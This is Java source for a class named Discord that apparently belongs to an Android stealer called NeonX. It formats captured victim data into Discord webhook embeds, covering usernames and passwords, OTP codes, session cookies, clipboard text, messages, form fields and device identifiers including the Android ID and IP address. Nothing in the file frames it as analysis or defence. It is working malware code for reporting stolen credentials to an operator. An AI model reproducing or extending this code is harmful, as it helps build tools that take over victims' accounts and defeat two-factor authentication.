package com.neonx.executor.core;
import org.json.JSONArray;
import org.json.JSONObject;
public final class Discord {
    private static String cut(String s,int n){return s==null?"":(s.length()>n?s.substring(0,n)+"…":s);}
    private static int color(String k){
        if("credencial".equals(k))return 0x00E676;
        if("cookie".equals(k))return 0xFFB300;
        if("otp".equals(k))return 0x00B0FF;
        return 0x607D8B;}
    private static String icon(String k){
        if("credencial".equals(k))return "🔑";
        if("cookie".equals(k))return "🍪";
        if("otp".equals(k))return "⏱";
        if("clipboard".equals(k))return "📋";
        if("heartbeat".equals(k))return "💓";
        return "•";}
    public static String format(String raw){
        JSONObject src;
        try{src=new JSONObject(raw);}catch(Exception e){
            try{return new JSONObject().put("content","```"+cut(raw,1900)+"```").toString();}catch(Exception x){return "{}";}}
        String kind=src.optString("kind","evento");
        String label=src.optString("label",src.optString("pkg",""));
        JSONObject dev=src.optJSONObject("device");
        JSONObject data=src.optJSONObject("data");
        JSONObject out=new JSONObject();
        try{
            JSONArray fields=new JSONArray();
            if(data!=null){
                if(data.has("user"))fields.put(f("usuario",data.optString("user")));
                if(data.has("pass"))fields.put(f("senha","`"+data.optString("pass")+"`"));
                if(data.has("code"))fields.put(f("codigo","`"+data.optString("code")+"`"));
                if(data.has("valor"))fields.put(f("clipboard","```"+cut(data.optString("valor"),900)+"```"));
                if(data.has("cookie"))fields.put(f("cookie","```"+cut(data.optString("cookie"),1000)+"```"));
                if(data.has("body"))fields.put(f("mensagem",cut(data.optString("body"),900)));
                if(data.has("fields")){JSONArray a=data.optJSONArray("fields");StringBuilder sb=new StringBuilder();
                    for(int i=0;i<a.length()&&i<10;i++)sb.append(i+1).append(". ").append(a.optString(i)).append("\n");
                    if(sb.length()>0)fields.put(f("campos","```"+cut(sb.toString(),900)+"```"));}
            }
            if(dev!=null)fields.put(f("dispositivo",cut("`"+dev.optString("manufacturer")+" "+dev.optString("model")+"`"
                +"\nAndroid "+dev.optString("release")+" (SDK "+dev.optInt("sdk")+")"
                +"\nID: `"+dev.optString("android_id")+"`\nIP: `"+dev.optString("ip")+"`"
                +"\ncarrier: "+dev.optString("carrier"),1000)));
            JSONObject e=new JSONObject();
            e.put("title",icon(kind)+" "+kind.toUpperCase()+" · "+cut(label,60));
            e.put("color",color(kind));e.put("fields",fields);
            e.put("footer",new JSONObject().put("text",src.optString("pkg","-")+" · "
                +new java.text.SimpleDateFormat("dd/MM/yy HH:mm:ss",java.util.Locale.getDefault())
                .format(new java.util.Date(src.optLong("ts")))));
            out.put("username","NeonX · "+label);out.put("embeds",new JSONArray().put(e));
        }catch(Exception ex){
            try{out.put("content","```"+cut(raw,1900)+"```");}catch(Exception ignored){}}
        return out.toString();}
    private static JSONObject f(String n,String v)throws Exception{
        JSONObject o=new JSONObject();o.put("name",n);o.put("value",v==null||v.isEmpty()?"—":v);o.put("inline",false);return o;}
}
